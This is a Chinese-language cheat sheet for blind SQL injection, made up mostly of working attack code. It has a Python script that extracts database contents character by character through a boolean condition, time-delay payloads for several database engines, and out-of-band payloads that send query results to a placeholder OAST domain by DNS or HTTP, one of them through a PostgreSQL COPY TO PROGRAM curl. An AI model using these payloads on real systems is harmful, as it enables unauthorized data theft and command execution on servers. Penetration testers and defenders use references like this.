# 盲注

## 布尔盲注

先找一对稳定分歧：真值与假值只差一个字符，其余参数、时间、UA 全不动。

```text
真：PARAM=1 AND 1=1
假：PARAM=1 AND 1=2
```

差异判定三选一：

- 响应长度固定差（`%{size_download}`）
- 状态码不同（200 / 302 / 404）
- 页面里的关键字符串出现/消失（"用户不存在" vs "密码错误"）

判出布尔位后按字符提取：

```python
import requests, sys

URL = "http://TARGET/ENDPOINT"
PARAM = "PARAM"

def true_cond(expr: str) -> bool:
    r = requests.get(URL, params={PARAM: f"1 AND ({expr})"}, timeout=10)
    return "已知的真值标志" in r.text

def extract(sql: str, maxlen: int = 64) -> str:
    out = ""
    for i in range(1, maxlen + 1):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            if true_cond(f"ASCII(SUBSTR(({sql}),{i},1))>{mid}"):
                lo = mid + 1
            else:
                hi = mid
        if lo == 32:
            break
        out += chr(lo)
    return out

print(extract("SELECT database()"))
```

MySQL 可用 `SUBSTR/ASCII`；MSSQL 用 `SUBSTRING/ASCII`；PostgreSQL 用 `SUBSTRING/ASCII`；Oracle 用 `SUBSTR/ASCII`。

## 时间盲注

无回显时用固定时延做布尔位：

```text
MySQL:      AND SLEEP(3)
MSSQL:      ; WAITFOR DELAY '0:0:3'--
PostgreSQL: ; SELECT pg_sleep(3)--
Oracle:     AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',3)
SQLite:     无内置睡眠，改用重查询
```

判定用基线校正：先测 5 次正常请求取中位数，再比较注入请求；单次 3s 不算，连续两次 ≥ 基线+2s 才算。

## 带外

布尔与时间都不稳时走 OAST：

```text
MySQL:      LOAD_FILE(CONCAT('\\\\',(SELECT database()),'.OAST_DOMAIN\\a'))
MSSQL:      EXEC master..xp_dirtree '\\OAST_DOMAIN\a'
Oracle:     UTL_HTTP.REQUEST('http://OAST_DOMAIN/'||(SELECT user FROM dual))
PostgreSQL: COPY (SELECT '') TO PROGRAM 'curl http://OAST_DOMAIN/'
```

回连只证明执行，数据提取用 DNS 子域编码或二次 HTTP 请求。
